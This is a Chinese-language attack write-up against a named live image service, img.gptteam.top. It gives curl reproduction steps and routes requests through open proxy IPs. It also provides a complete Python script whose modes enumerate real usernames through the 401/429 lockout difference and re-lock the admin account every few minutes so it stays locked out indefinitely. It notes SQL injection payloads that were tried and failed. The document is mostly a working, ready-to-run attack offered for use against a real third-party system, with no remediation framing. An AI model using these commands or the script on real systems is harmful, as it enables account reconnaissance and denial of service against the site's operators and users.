# img.gptteam.top 登录锁定按用户名全局计数（用户名枚举 + 登录 DoS）

## 前置条件
- 目标可达：`https://img.gptteam.top`（Cloudflare 前置，直接 curl 即可，无需处理验证码，登录接口无图形/算术验证码）。
- 无需任何账号，只需知道或猜到目标用户名。
- 锁定全局按用户名生效：出口 IP 不影响计数。

## 指纹/基线
```
GET /api/session HTTP/2
Host: img.gptteam.top
User-Agent: <任意正常浏览器 UA>
→ 401 {"detail":"请先登录"}

OPTIONS /api/auth/login → 405，Allow: POST
```

## 响应判据（唯一三种）
| HTTP | body | 含义 |
|---|---|---|
| 401 | `{"detail":"用户名或密码错误"}` | 用户名不存在 **或** 口令错且该用户名尚未触发阈值 |
| 429 | `{"detail":"登录失败，请稍后再试"}` | 该**真实用户名**已在服务端全局锁定（先于口令校验） |
| 200 | 登录成功 | 口令正确且未处于锁定期 |

判读规则：
- 对同一用户名连续打 1 次错误口令：401 → 该名字可能真实存在，也可能不存在。
- 连续打 3-5 次：若第 4 次起变成 429 → **真实账号**；若始终 401（连打 20 次也一样）→ **不存在**。这是枚举 oracle 的核心。
- 反之，429 也是一个「该名字真实存在」的强信号，而且不需要看密码策略差异。

## 复现步骤（完整命令）

### 1. 不存在用户名永不锁定（对照组）
```bash
for i in 1 2 3 4 5; do
  curl -s -o /dev/null -w "%{http_code}\n" -X POST https://img.gptteam.top/api/auth/login \
    -H 'Content-Type: application/json' \
    -d '{"username":"zz_nonexist_same_9","password":"x"}'
done
# 实测：401 x5，永不 429；另 8 个随机不存在用户名同样全 401
```

### 2. admin 真实存在，3-5 次失败后全局锁定
```bash
for p in zzkill0 zzkill1 zzkill2 zzkill3; do
  echo -n "$p -> "
  curl -s -o /tmp/b -w "%{http_code} " -X POST https://img.gptteam.top/api/auth/login \
    -H 'Content-Type: application/json' \
    -d "{\"username\":\"admin\",\"password\":\"$p\"}"
  cat /tmp/b; echo
done
# 实测：401 401 401 然后 429 {"detail":"登录失败，请稍后再试"}
```

### 3. 换全新出口 IP 仍 429（证明与 IP 无关）
先用不相关接口验活代理（避免把代理故障误判成 429）：
```bash
P=http://198.244.254.77:3128
curl -x $P -s -o /dev/null -w '%{http_code}\n' https://img.gptteam.top/robots.txt   # 200 = 代理可用
curl -x $P -s -i -X POST https://img.gptteam.top/api/auth/login \
  -H 'Content-Type: application/json' -d '{"username":"admin","password":"any"}'
# 实测：429（该代理从未访问过目标）
# 另测 164.92.105.30:1080、16.51.53.116:15311、104.219.55.50:8118 均 429
```

### 4. 计数按用户名独立 + 枚举 test123
```bash
# admin 已 429 时，同 IP 打别的用户名仍走 401
curl -s -i -X POST https://img.gptteam.top/api/auth/login \
  -H 'Content-Type: application/json' -d '{"username":"test123","password":"zzother_wrong"}'
# 401 → 说明不是 IP 级/全局限流

# test123 连 3 次错误 → 第 4 次 429 → 真实账号
for i in 1 2 3; do curl -s -o /dev/null -X POST https://img.gptteam.top/api/auth/login \
  -H 'Content-Type: application/json' -d '{"username":"test123","password":"wrong'$i'"}'; done
curl -s -i -X POST https://img.gptteam.top/api/auth/login \
  -H 'Content-Type: application/json' -d '{"username":"test123","password":"wrong4"}'
# 实测：第 4 次 429
```

### 5. 归一化绕不过
`Admin` / `ADMIN` / `aDmin` / `"admin "` / `" admin"` 与 `admin` 共享同一锁定（服务端 strip + lower 后计数）。换大小写、加空格不能重置计数。

### 6. 周期性锁死 admin（登录 DoS）
```bash
# 静置 5-9 分钟等 admin 恢复；验证恢复：
curl -s -o /dev/null -w '%{http_code}\n' -X POST https://img.gptteam.top/api/auth/login \
  -H 'Content-Type: application/json' -d '{"username":"admin","password":"wrong"}'
# 401 = 已恢复

# 再打 5 个错误口令重新锁死；之后每 4-5 分钟重复一次即可无限延长（实测每轮后可维持 ≥5 分钟）
for i in 1 2 3 4 5; do
  curl -s -o /dev/null -X POST https://img.gptteam.top/api/auth/login \
    -H 'Content-Type: application/json' -d "{\"username\":\"admin\",\"password\":\"keep$i\"}"
  sleep 1
done
```

## 自动化脚本
```python
#!/usr/bin/env python3
# img_gptteam_login_lockout.py
# 用法:
#   python img_gptteam_login_lockout.py probe admin            # 单账号探测（3 次）
#   python img_gptteam_login_lockout.py enum users.txt         # 用户名枚举（会锁真实账号）
#   python img_gptteam_login_lockout.py keepadmin admin --interval 240 --rounds 3
#   [--proxy http://ip:port]  [--base https://img.gptteam.top]
import argparse, json, sys, time, urllib.request, urllib.error

def post(base, username, password, proxy=None):
    url = base.rstrip('/') + '/api/auth/login'
    data = json.dumps({"username": username, "password": password}).encode()
    req = urllib.request.Request(url, data=data, method='POST',
                                 headers={'Content-Type': 'application/json',
                                          'User-Agent': 'Mozilla/5.0'})
    op = urllib.request.build_opener(urllib.request.ProxyHandler(
        {'http': proxy, 'https': proxy} if proxy else {}))
    try:
        with op.open(req, timeout=15) as r:
            return r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, str(e)

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('mode', choices=['probe', 'enum', 'keepadmin'])
    ap.add_argument('arg')
    ap.add_argument('--base', default='https://img.gptteam.top')
    ap.add_argument('--proxy', default=None)
    ap.add_argument('--interval', type=int, default=240)
    ap.add_argument('--rounds', type=int, default=3)
    a = ap.parse_args()

    if a.mode == 'probe':
        seq = []
        for i in range(3):
            s, b = post(a.base, a.arg, f'probe_wrong_{i}', a.proxy)
            seq.append(s)
            print(f'[{i+1}] {s} {b[:120]}')
        print('VERDICT:', 'REAL_ACCOUNT (hit 429)' if 429 in seq else 'NOT_LOCKED_YET (401 only)')

    elif a.mode == 'enum':
        for name in open(a.arg, encoding='utf-8'):
            name = name.strip()
            if not name:
                continue
            s3 = s4 = 0
            for i in range(3):
                s, _ = post(a.base, name, f'e_{i}', a.proxy)
                s3 = s
                time.sleep(0.8)
            if s3 == 429:
                print(f'{name}\tREAL (locked at attempt<=3)')
                continue
            s4, _ = post(a.base, name, 'e_4', a.proxy)
            print(f'{name}\t' + ('REAL (locked at 4)' if s4 == 429 else 'NOT_EXIST (401 forever)'))
            time.sleep(0.8)

    elif a.mode == 'keepadmin':
        for r in range(a.rounds):
            # 先确认当前是否 429，恢复则重新锁
            s, _ = post(a.base, a.arg, 'check', a.proxy)
            print(f'round {r+1} probe -> {s}')
            for i in range(5):
                post(a.base, a.arg, f'keep_{r}_{i}', a.proxy)
                time.sleep(0.8)
            s, _ = post(a.base, a.arg, 'check2', a.proxy)
            print(f'round {r+1} after 5 fails -> {s} (期望 429)')
            if r < a.rounds - 1:
                time.sleep(a.interval)

if __name__ == '__main__':
    main()
```

## 失败时的常见原因
- 直接 `401` 没等到 `429`：阈值不是 3 次，或失败计数只对「存在」的用户名累加；继续加到 5-8 次。若 20 次还全 401，该用户名不存在。
- 换 IP 后立刻 401：说明目标版本把计数键做成了 `(IP, username)` 或纯 IP 限流，此条不适用。
- 得到 Cloudflare 403/挑战页：加正常浏览器 UA，降低频率；本接口实测不需要过挑战。
- 注入类 payload（`admin' AND SLEEP(3)--`、`admin'||pg_sleep(3)--` 等 9 组）实测全部 401、响应约 120ms，无延时/报错 —— 该接口不是 SQL 注入面，别在这上面耗时间。
- 429 后以为账号密码错了：锁定期检查先于口令校验，正确口令同样 429；别把 429 当成凭据错误。

## 影响与利用
- **用户名枚举**：401/429 二分即可判真实账号（已确认 `admin`、`test123`）。
- **登录 DoS**：锁定按用户名全局、跨 IP 生效、自动恢复可反复触发；每 4-5 分钟投喂 5 个错误口令即可把管理员长期锁在门外。
- 归一化（大小写/首尾空格）不会重置计数，无法用变体规避服务端锁定。